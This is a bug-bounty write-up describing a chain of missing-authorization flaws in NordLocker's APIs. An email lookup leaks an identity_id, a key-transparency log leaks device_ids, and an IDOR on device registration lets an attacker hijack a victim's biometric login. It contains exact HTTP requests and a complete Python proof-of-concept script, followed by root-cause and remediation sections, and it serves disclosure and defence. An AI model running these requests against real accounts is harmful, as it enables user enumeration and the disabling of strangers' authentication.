---
title: "NordLocker: Chaining Email Lookup, identity_id Disclosure and a Device-Ownership IDOR into a Cross-Device Takeover Disabling Victim's Biometric Login"
date: 2026-11-29 00:00:00 +0000
categories: [Web, Broken Access Control]
tags: [bugbounty, api, idor, broken-access-control, nordlocker, account-takeover]
description: "Three endpoints across two NordLocker services share the same missing check. Chained together, they let an attacker disable a stranger's biometric login starting from nothing but their email address."
---
 
## Target
 
`api.nordlocker.com` and `crypto-identity.nordlocker.com`: backend services of [NordLocker](https://nordlocker.com), an end-to-end encrypted cloud storage and file sharing product from Nord Security (the company behind NordVPN). Files are encrypted client-side and shared through "lockers" or share links, so account privacy and the integrity of per-user device/authentication state are both part of the product's core promise.

![Descripción](/assets/img/posts/Screenshot%202026-11-29%20150337.png)
 
## Summary
 
Three endpoints, two services, the same missing check: none of them verify that the caller has a relationship (self, shared locker, shared organization, pending invite) with the target identity. Chained, they turn a bare email address into a full takeover of a stranger's biometric login:
 
1. `GET /v2/users/identities/trust/keys?emails[]=<email-a>&emails[]=<email-b>` resolves a batch of arbitrary emails to `identity_id` + `public_key`, with no relationship required.

![Descripción](/assets/img/posts/2026-11-29_12-44.png)
 
2. `GET /v1/identities/{identity_id}` (`crypto-identity.nordlocker.com`) returns that identity's full key-transparency log, including the target's `device_id`, for any `identity_id`, with no relationship check.

![Descripción](/assets/img/posts/2026-11-29_12-43.png)
 
3. `PUT /v1/users/self/devices/{device_id}` never verifies that `{device_id}` or the `app_user_id` in the body belong to the caller. Supplying the target's `device_id` together with the attacker's own `app_user_id` reassigns that device row to the attacker, disabling the victim's biometric login and handing the attacker a working biometric session in its place.
Each step's output feeds directly into the next. I confirmed the full chain against accounts with no relationship whatsoever (no shared locker, no shared link, no shared organization), and confirmed the final step's effect with a scripted, repeatable reproduction between two test accounts I control.

![Descripción](/assets/img/posts/2026-11-29_13-47.png)
 
**Why this is a bug and not by-design:** a sibling endpoint, `GET /v2/users/identities/map`, already returns `404 Not Found` when no relationship exists between caller and target. Same API, same control, it simply was not applied to any of the three endpoints below.
 
## Background
 
`identities/trust/keys` exists to resolve the public key of someone you intend to share a locker with, a legitimate lookup in any E2EE sharing flow. `crypto-identity/.../identities/{id}` is a key-transparency log, letting a client detect if an identity's keys have been tampered with. `PUT /users/self/devices/{device_id}` is meant to let a user register or update their own device for biometric login.
 
Each of these is defensible in isolation, scoped to the right owner. The problem starts the moment you follow what an attacker can actually do with them end to end, starting from the cheapest thing to know about someone: their email address.
 
## Proof of Concept
 
### Step 1: Resolve an email to an identity_id, no relationship required
 
```http
GET /v2/users/identities/trust/keys?emails[]=<victim_email> HTTP/2
Host: api.nordlocker.com
Authorization: Bearer token:<ATTACKER_TOKEN>
```
 
Response:
 
```json
[
  {
    "user_uuid": "9d7fffd3-5a22-4c9b-b6f6-af17e236befd",
    "email": "<victim_email>",
    "identity_id": "9d7fffd3-5a22-4c9b-b6f6-af17e236befd",
    "identity_key_id": "7254ebb6-9616-445d-9591-b440b1f67546",
    "public_key": "5WhktgNUBSEVd73vKP4uSeprfkloO1RFoka7yIGhJ0E=",
    "dek_info": "XChaCha20-Poly1305-IETF",
    "version": "1.2.0"
  }
]
```
 
The endpoint accepts a batched `emails[]` parameter, returning an entry for every email that has a NordLocker account and silently dropping the ones that don't, no error, no placeholder, no added latency. A full contact list or breach dump can be checked against NordLocker's user base in a single request, with no prior relationship to any of the resolved accounts.
 
### Step 2: Use the identity_id to pull the victim's device history
 
```http
GET /v1/identities/9d7fffd3-5a22-4c9b-b6f6-af17e236befd HTTP/2
Host: crypto-identity.nordlocker.com
Authorization: Bearer token:<ATTACKER_TOKEN>
```
 
Response:
 
```json
{
  "entries": [
    {
      "identity_id": "9d7fffd3-5a22-4c9b-b6f6-af17e236befd",
      "sequence": 1,
      "version": 1,
      "entry_type": "ROOT_DEVICE",
      "created_at": "2026-11-28T12:31:35.043Z",
      "created_by": {
        "device_id": "d659112e-6298-4330-bd32-7dd5b1c92a8a",
        "signature": "nxmYVi1PTB+L7Z+eeZsdw0eULK9PQ7xYhzJltdM+NtgiAiibcApbOx5TlwQbvji4NYtlUb0DeAV4fS+cbHY3DQ=="
      },
      "device_id": "d659112e-6298-4330-bd32-7dd5b1c92a8a",
      "permissions": 1,
      "encryption_public_key": "Gup0XaPAz9CU7lwEL7F10HjfTc4dTbhuVbkA6sPRQV8=",
      "signature_public_key": "5WhktgNUBSEVd73vKP4uSeprfkloO1RFoka7yIGhJ0E=",
      "self_signature": "vDTU79GGtwVX9LP8PmuLvu371BAwwRbOgXjaKtQcC7wDlLJlgu1pYzBOWeNP56qQ9M41jWC6dbHOp5Av846ICg=="
    },
    {
      "identity_id": "9d7fffd3-5a22-4c9b-b6f6-af17e236befd",
      "sequence": 2,
      "version": 1,
      "entry_type": "IDENTITY_KEY",
      "created_at": "2026-11-28T12:31:35.044Z",
      "created_by": {
        "device_id": "d659112e-6298-4330-bd32-7dd5b1c92a8a",
        "signature": "g9VnXHYaQFE1whvsAAjk05o4WIIuPlulRWTfrr8r23VhFMTgyTXLlB84rm7FaBfwgfhPTz5A0SWfeTbNW0nqAg=="
      },
      "identity_public_key": "Bb0sbSVyEzwPfDY8JqMlByIKBH8YF491m2QOc9AxpAQ="
    }
  ]
}
```
 
Public keys and signatures in this log aren't secret by design, they have to be retrievable for encryption and signature verification to work. But the endpoint returns the *entire* history, not just the current key: every device ever linked, its `device_id`, and the exact timestamp it was created. That's operational metadata a legitimate sharing flow never needs, and it's exactly what feeds step 3: the victim's `device_id`.
 
### Step 3: Take over the leaked device_id
 
*Initial discovery.* Sending the target's `device_id` in the URL with an arbitrary `app_user_id` in the body is accepted outright:
 
```http
PUT /v1/users/self/devices/6df2c31b-359c-4fcd-a34d-450273f94815 HTTP/2
Host: api.nordlocker.com
Authorization: Bearer token:<ATTACKER_TOKEN>
Content-Type: application/json
 
{"name":"PoC-device","os":"android","app_version":"4.7.0","pns_token":"<ANYTHING-HERE>","app_user_id":"<ATTACKER_UUID>","biometric_enrolled":true,"device_type":"mobile"}
```
 
→ `201 Created`. At the time, there was no read endpoint to confirm which account the row actually ended up under, so I built a controlled two-account reproduction to observe the effect directly.
 
*Confirmed reproduction.* Two accounts I control, attacker **B** and victim **G**, both logged in via `/v1/users/oauth/login` as `platform=android` to unlock `/v1/users/self/*`. The observable signal is a biometric-session oracle: `POST /v1/users/self/biometric-sessions` returns `201` if the caller's identity has an enrolled device, `404` otherwise.
 
```
attacker B: user_uuid 6b54aba2-6781-4cf3-914f-f25c84736633, platform=android
victim   G: user_uuid 9d7fffd3-5a22-4c9b-b6f6-af17e236befd, platform=android, device=d659112e-6298-4330-bd32-7dd5b1c92a8a
 
1) baseline: victim has its own enrolled device
   PUT  device d659112e… by victim    enrolled=True  -> 201
   POST biometric-session as victim                  -> 201 {"id":"01a2276e-2dff-7017-92e6-2c55732f3a79","status":"pending"}
 
2) victim disables its device
   PUT  device d659112e… by victim    enrolled=False -> 201
   POST biometric-session as victim                  -> 404 {"code":7005,"message":"Biometric enrolled devices could not be found"}
 
3) attacker takes the victim's device row (path device_id = victim's, leaked in step 2 above)
   PUT  device d659112e… by attacker  enrolled=True   -> 201
 
4) result: victim lost enrollment, attacker gained it
   POST biometric-session as victim                  -> 404 {"code":7005,"message":"Biometric enrolled devices could not be found"}
   POST biometric-session as attacker                -> 201 {"id":"01a2276e-34f7-70fe-8d35-132db90feda7","status":"pending"}
 
5) restore victim's device (cleanup)
   PUT  device d659112e… by victim    enrolled=True   -> 201
   POST biometric-session as victim                  -> 201 {"id":"01a2276e-37a8-7075-aa95-bf7b3395e523","status":"pending"}
```

![Descripción](/assets/img/posts/Screenshot%202026-11-29%20151428.png)

 
Step 3 confirms the server never checks whether `{device_id}` already belongs to the caller, nor validates that `app_user_id` in the body matches the authenticated session, despite `self` in the route name implying exactly that scoping.

## Python script

```bash
#!/usr/bin/env python3
"""
NordLocker device-registration IDOR: observable PoC (test accounts only).

Bug: PUT https://api.nordlocker.com/v1/users/self/devices/{deviceId}
Any authenticated account can reassign another user's device row by supplying
the victim's device_id. There is no GET for the device row, so the observable
effect is the biometric-enrollment oracle:

  victim creates biometric session before takeover -> 201
  attacker takes the victim's device row            -> 201
  victim creates biometric session after takeover   -> 404 (lost the device)
  attacker creates biometric session after takeover -> 201 (gained it)
  victim restores its own device                    -> 201

Run with your own test-account Android tokens. The script restores the victim's
device and deletes pending sessions at the end. Do not point it at real users.


If you only have one account, create a second free account and log in through
/v1/users/oauth/login with a device_id and
  X-NordLocker-Client: platform="android", version="4.7.0", os="Android 14"
The exchange (/v2/users/oauth/token) returns platform=android and unlocks
/v1/users/self/*.
"""

import base64
import datetime
import json
import os
import sys
import time

import requests

API = "https://api.nordlocker.com"
ATTACKER_TOKENS = ""
VICTIM_TOKENS = ""


def headers(token):
    return {
        "Authorization": f"Bearer token:{token}",
        "Accept": "application/json",
        "Content-Type": "application/json",
        "X-NordLocker-Client": 'platform="android", version="4.7.0", os="Android 14"',
        "User-Agent": "NordLocker Android (prodv4/4.7.0) Android 34",
    }


def load(path):
    if not os.path.exists(path):
        sys.exit(f"missing token file: {path}")
    return json.load(open(path))


def sessions(token):
    r = requests.get(f"{API}/v1/users/self/biometric-sessions",
                     headers=headers(token), timeout=25)
    return r.json().get("sessions", []) if r.ok else []


def clean_sessions(token):
    for s in sessions(token):
        requests.delete(f"{API}/v1/users/self/biometric-sessions/{s['id']}",
                        headers=headers(token), timeout=25)
    time.sleep(0.5)


def create_session(token, identity_id, label):
    exp = (datetime.datetime.now(datetime.UTC) + datetime.timedelta(seconds=30)) \
        .strftime("%Y-%m-%dT%H:%M:%SZ")
    body = {
        "identity_id": identity_id,
        "public_key": base64.b64encode(os.urandom(32)).decode(),
        "expires_at": exp,
    }
    r = requests.post(f"{API}/v1/users/self/biometric-sessions",
                      headers=headers(token), json=body, timeout=25)
    print(f"  POST biometric-session as {label:9} -> {r.status_code} {r.text[:120]}")
    return r


def put_device(token, device_id, app_user_id, enrolled, label):
    body = {
        "name": "PoC-device",
        "os": "android",
        "app_version": "4.7.0",
        "pns_token": "f" + "a" * 151,
        "app_user_id": app_user_id,
        "biometric_enrolled": enrolled,
        "device_type": "mobile",
    }
    r = requests.put(f"{API}/v1/users/self/devices/{device_id}",
                     headers=headers(token), json=body, timeout=25)
    print(f"  PUT  device {device_id[:8]}… by {label:9} enrolled={enrolled} -> {r.status_code} {r.text[:80]}")
    return r


def main():
    b = load(ATTACKER_TOKENS)
    g = load(VICTIM_TOKENS)
    bt, gt = b["token"], g["token"]
    b_uid, g_uid = b["user_uuid"], g["user_uuid"]
    g_dev = g["device_id"]

    print("attacker B:", b["user_id"], b_uid, "platform=", b.get("platform"))
    print("victim   G:", g["user_id"], g_uid, "platform=", g.get("platform"),
          "device=", g_dev)
    print()

    clean_sessions(bt)
    clean_sessions(gt)
    try:
        print("1) baseline: victim has its own enrolled device")
        put_device(gt, g_dev, g_uid, True, "victim")
        create_session(gt, g_uid, "victim")

        print("\n2) victim disables its device; victim has no enrolled device")
        put_device(gt, g_dev, g_uid, False, "victim")
        create_session(gt, g_uid, "victim")

        print("\n3) attacker takes the victim's device row (path device_id = victim's)")
        put_device(bt, g_dev, b_uid, True, "attacker")

        print("\n4) result: victim lost enrollment, attacker gained it")
        create_session(gt, g_uid, "victim")
        create_session(bt, b_uid, "attacker")

        print("\n5) restore victim's device")
        put_device(gt, g_dev, g_uid, True, "victim")
        create_session(gt, g_uid, "victim")
    finally:
        clean_sessions(bt)
        clean_sessions(gt)
        print("\ncleaned pending sessions; victim device restored.")


if __name__ == "__main__":
    main()
```

 
### The full chain
 
```
attacker knows: victim's email only
        |
        v
GET /v2/users/identities/trust/keys?emails[]=victim@email.com   (no relationship check) -> identity_id
        |
        v
GET /v1/identities/{identity_id} on crypto-identity.nordlocker.com (no relationship check) -> device_id
        |
        v
PUT /v1/users/self/devices/{device_id}  (no ownership check)
        |
        v
victim's biometric auth disabled; attacker now holds a working biometric session
```
 
## Root Cause
 
All three endpoints authenticate the caller (a valid Bearer token is required) but never authorize the specific target being accessed:
 
- `trust/keys` doesn't check whether the caller has any relationship with the resolved emails.
- `crypto-identity/.../identities/{id}` doesn't check whether the caller has any relationship with the identity.
- `PUT /v1/users/self/devices/{device_id}` doesn't check whether the `device_id` (or the `app_user_id` in the body) belongs to the caller, despite the `self` in the route implying per-caller scoping.
`GET /v2/users/identities/map` already implements the correct check elsewhere in the same API, confirming this is a missing-parity gap rather than intentional design.
 
## Impact
 
- **Authentication denial-of-service on an arbitrary account**, reachable from nothing but the target's email address: an attacker can remotely disable someone's biometric login with zero interaction or awareness from the victim.
- **Device-slot hijack:** beyond breaking the victim's access, the attacker claims the device row and obtains a working biometric session under their own identity using it.
- **Bulk account-existence confirmation and device fingerprinting** as the reconnaissance layer that makes the takeover possible: step 1 confirms who uses NordLocker from a list of emails, and step 2 exposes per-device timestamps and identifiers for any account.
- **Not yet confirmed:** whether the attacker-controlled `pns_token`/`app_version`/`os` fields accepted in the step-3 write could be leveraged further (e.g. push-notification interception or interference with other login-approval flows). Flagging this as an open question rather than a confirmed finding.
What this does **not** impact, to keep the picture accurate: no encrypted file content is exposed, no private keys or session tokens are exposed, and end-to-end encryption itself is not broken. The confirmed impact is scoped to biometric-auth availability and device-row ownership.
 
## Remediation
 
1. On `PUT /v1/users/self/devices/{device_id}`, require that `{device_id}` already belongs to the authenticated caller before allowing any update; reject otherwise, and only allow creating a *new* row when the ID doesn't exist for any account. Derive ownership from the session, never trust `app_user_id` in the request body.
   
2. Apply the relationship check already enforced on `GET /v2/users/identities/map` to `GET /v2/users/identities/trust/keys` and to `GET /v1/identities/{identity_id}` on `crypto-identity.nordlocker.com`.
   
3. If a full historical key/device log must remain available for auditing between parties with an existing relationship, restrict unrelated callers to the current key entry only.
 
4. Rate-limit and audit-log the batched `emails[]` lookup.
 
5. Notify a user when their enrolled device is deactivated or replaced, as defense-in-depth against this class of bug.
 
6. Audit other endpoints across both services for the same authenticate-but-don't-authorize pattern, since it has now appeared in three separate places.
